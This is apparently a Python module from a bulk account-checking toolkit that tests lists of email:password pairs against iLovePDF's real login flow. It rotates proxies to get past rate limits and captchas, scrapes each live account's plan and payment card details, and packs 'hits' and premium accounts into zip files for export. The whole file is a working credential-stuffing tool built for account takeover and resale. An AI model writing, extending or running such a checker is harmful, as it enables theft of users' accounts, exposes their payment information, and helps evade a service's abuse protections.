"""iLovePDF checker (requests-only).

Route reused from original-shop ilovepdf.py (proven live 2026-12-06):
GET www.ilovepdf.com/login (CSRF) -> POST /login LoginForm ->
GET /user/info JSON {user:{premium,current_subscription,last_payment,
country,team_role,signatures_left,...}}. Wrong password text
"Incorrect username or password." Premium bool is subscription truth;
Business when team/users>1. Expiry probed defensively from
/user/subscription page (hide if absent, never invented).
"""
from __future__ import annotations
import datetime, json, os, re
import streamcheck as sc

SERVICE = "iLovePDF"; EMOJI = "❤️"; CMD = "ilovepdf"; TV_CMD = "ilovepdf"
BULK_CAP = 500; BULK_CONCURRENCY = 2; GATE_START = 1; BULK_DELAY_S = 0.5
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.ilovepdf.com"
parse_ilovepdf_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_ilovepdf_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=("PHPSESSID",))
def extract_ilovepdf_code(text): return None
_PROXIES = [p for p in os.environ.get(
    "ILOVEPDF_PROXIES",
    "socks5h://127.0.0.1:18084,socks5h://127.0.0.1:18083,"
    "socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18085").split(",") if p.strip()]
_bad_until = {}
def _session(proxy=None):
    return sc.make_session(BASE, BASE + "/login",
                           proxy=proxy if proxy is not None
                           else os.environ.get("RESI_PROXY"))
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email), "checked_at": sc.checked_at()}, "token": None}

def _parse_user_info(text):
    try: data = json.loads(text or "")
    except Exception: return None
    if isinstance(data, str):
        try: data = json.loads(data)
        except Exception: return None
    if isinstance(data, dict):
        user = data.get("user")
        return user if isinstance(user, dict) else None
    return None

def _extra(user):
    skip = {"token", "loginkey", "email", "name", "avatar", "limits",
            "current_subscription", "last_payment", "stripe_customer"}
    out = {}
    def walk(obj, prefix=""):
        if isinstance(obj, dict):
            for k, v in obj.items():
                if str(k).lower() in skip: continue
                walk(v, prefix + str(k) + "_")
        elif isinstance(obj, (str, int, float, bool)) and obj not in ("", None):
            out[prefix.rstrip("_")] = obj
    walk(user)
    return out or None

def build_capture(email, user, live_check=None, expiry=None):
    u = user or {}
    sub = u.get("current_subscription") if isinstance(u.get("current_subscription"), dict) else {}
    pay = u.get("last_payment") if isinstance(u.get("last_payment"), dict) else {}
    premium = u.get("premium")
    is_premium = True if premium is True else (False if premium is False else None)
    users = sub.get("users")
    try: users = int(users)
    except Exception: users = None
    business = bool(u.get("team_role")) or (users is not None and users > 1)
    plan = None
    if is_premium:
        plan = "Business" if business else "Premium"
    elif is_premium is False:
        plan = "Free"
    country = u.get("country") or pay.get("country_card")
    cap = {
        "membership": plan if plan else "Plan unknown",
        "plan": plan, "is_premium": is_premium,
        "plan_active": True if is_premium else None,
        "plan_unknown": True if is_premium is None else None,
        "subscription_status": "Active" if is_premium else ("Free" if is_premium is False else None),
        "expiry": expiry, "days_left": sc.days_left(expiry) if expiry else None,
        "billing_cycle": sub.get("interval"), "provider": sub.get("provider") or pay.get("provider"),
        "team_users": users, "team_role": u.get("team_role"),
        "signatures": sub.get("signatures"), "signatures_left": u.get("signatures_left"),
        "sms_left": u.get("sms_left"), "certificates_left": u.get("certificates_left"),
        "intelligence_left": u.get("intelligence_left"),
        "can_trial": True if u.get("can_trial") else None,
        "payment_gateway": pay.get("gateway"), "payment_type": pay.get("type"),
        "payment_brand": pay.get("brand_card"), "payment_last4": pay.get("last_card"),
        "payment_exp": (f"{pay.get('exp_month_card')}/{pay.get('exp_year_card')}"
                        if pay.get("exp_month_card") and pay.get("exp_year_card") else None),
        "country": sc.country_label(country) if country else None,
        "country_code": str(country).upper() if country and len(str(country)) == 2 else None,
        "email_masked": sc.mask_email(email),
        "email_verified": True if u.get("active") in (1, True, "1") else (False if u.get("active") in (0, False, "0") else None),
        "username": u.get("name"), "account_id": u.get("id"), "mode": u.get("mode"),
        "extra_fields": _extra(u),
        "login_route": "ilovepdf.com/login form + /user/info mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items() if v not in (None, "", [], {})}

def _probe_expiry(s):
    for path in ("/user/subscription", "/user"):
        try:
            resp = sc.request(s, "get", BASE + path, timeout=15)
            text = re.sub(r"<[^>]+>", " ", resp.text or "")
            m = re.search(r"(?:renew|expir|next payment|valid until)[^0-9]{0,60}"
                          r"(\d{4}-\d{2}-\d{2}|\d{1,2}[/-]\d{1,2}[/-]\d{2,4})", text, re.I)
            if m:
                d = sc.fmt_date(m.group(1))
                if d: return d
        except Exception:
            pass
    return None

def _check_once(email, password, s):
    try:
        page = sc.request(s, "get", BASE + "/login", timeout=20)
        if page.status_code == 429:
            return _fail("rate_limited", "iLovePDF rate-limited login (429).", email)
        m = re.search(r'name="_csrf-ilovepdf" value="([^"]+)"', page.text or "")
        if not m:
            cls = sc.classify_error(SERVICE, page.status_code, page.text or "")
            if cls: return _fail(cls[0], cls[1], email)
            return _fail("login_rejected", "iLovePDF login page has no CSRF token.", email)
        resp = sc.request(s, "post", BASE + "/login",
                          data={"_csrf-ilovepdf": m.group(1),
                                "LoginForm[email]": email,
                                "LoginForm[password]": password},
                          headers={"Referer": BASE + "/login",
                                   "Content-Type": "application/x-www-form-urlencoded"},
                          timeout=25)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name else "network_error",
                     "iLovePDF login network error (%s)." % type(exc).__name__, email)
    text = resp.text or ""
    final = str(getattr(resp, "url", "") or "")
    if "Incorrect username or password" in text:
        return _fail("wrong_password", "iLovePDF email/password doesn't match.", email)
    if resp.status_code == 429:
        return _fail("rate_limited", "iLovePDF rate-limited login (429).", email)
    if "verification code is incorrect" in text.lower():
        return _fail("bot_blocked", "iLovePDF captcha required on login.", email)
    if "/login" in final:
        return _fail("wrong_password", "iLovePDF login did not complete.", email)
    try:
        info = sc.request(s, "get", BASE + "/user/info",
                          headers={"Referer": BASE + "/"}, timeout=20)
    except Exception as exc:
        return _fail("network_error", "iLovePDF user/info network error.", email)
    user = _parse_user_info(info.text or "")
    if not user:
        cls = sc.classify_error(SERVICE, info.status_code, info.text or "")
        if cls: return _fail(cls[0], cls[1], email)
        return _fail("login_rejected", "iLovePDF /user/info returned no user.", email)
    if str(user.get("email") or "").strip().lower() != (email or "").strip().lower():
        return _fail("login_rejected", "iLovePDF account mismatch after login.", email)
    expiry = _probe_expiry(s) if user.get("premium") else None
    cap = build_capture(email, user, "login ok", expiry=expiry)
    return {"alive": True, "verdict": "alive", "detail": "iLovePDF login ok.",
            "email": email, "capture": cap, "token": None}


def check_ilovepdf_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session)
    import time
    last = None
    for proxy in _PROXIES:
        if _bad_until.get(proxy, 0) > time.time():
            continue
        result = _check_once(email, password, _session(proxy))
        if result["verdict"] not in ("rate_limited", "bot_blocked",
                                     "network_error", "network_timeout"):
            return result
        _bad_until[proxy] = time.time() + 600
        last = result
    if last is not None:
        return last
    return _check_once(email, password, _session())

def check_ilovepdf_cookies(cookies, source_name=""):
    return _fail("unsupported", "iLovePDF cookie check not supported; use mail:pass.")
def try_ilovepdf_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported", "detail": "iLovePDF has no TV code login."}

CAPTURE_ROWS = [("Membership","membership"),("Plan","plan"),("Status","subscription_status"),
 ("Premium","is_premium"),("Expiry","expiry"),("Days left","days_left"),
 ("Billing cycle","billing_cycle"),("Provider","provider"),("Team users","team_users"),
 ("Team role","team_role"),("Signatures","signatures"),("Signatures left","signatures_left"),
 ("SMS left","sms_left"),("Certificates left","certificates_left"),
 ("Intelligence left","intelligence_left"),("Can trial","can_trial"),
 ("Payment gateway","payment_gateway"),("Payment type","payment_type"),
 ("Payment brand","payment_brand"),("Payment last4","payment_last4"),
 ("Payment exp","payment_exp"),("Country","country"),("Username","username"),
 ("Email","email_masked"),("Email verified","email_verified"),("Mode","mode"),
 ("Account ID","account_id"),("Extra fields","extra_fields"),
 ("Login route","login_route"),("Live check","live_check"),("Checked at","checked_at")]
_FREE_NA = {"expiry","days_left","billing_cycle","provider","team_users","team_role",
            "signatures","payment_gateway","payment_type","payment_brand",
            "payment_last4","payment_exp"}
_GROUPS = [("Plan","crown","👑",("membership","plan","subscription_status","is_premium","expiry","days_left","billing_cycle","provider","team_users","team_role","signatures","signatures_left","sms_left","certificates_left","intelligence_left","can_trial")),
 ("Payment","card","💳",("payment_gateway","payment_type","payment_brand","payment_last4","payment_exp")),
 ("Account","user","👤",("country","username","email_masked","email_verified","mode","account_id","extra_fields")),
 ("Check","key","🔑",("login_route","live_check","checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_ilovepdf_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS, _FREE_NA, footer)
def format_ilovepdf_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_ilovepdf_progress(done, total, hits=0, premium=0, free=0, failed=0, stage="checking", skipped=0, elapsed_s=None, last_hits=None, bad=None, errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium, free, failed, stage, skipped, elapsed_s=elapsed_s, last_hits=last_hits, bad=bad, errors=errors, on_hold=on_hold, expired=expired)
def format_ilovepdf_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta, stopped)
def render_results_file(results, source_name="", meta=None, stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
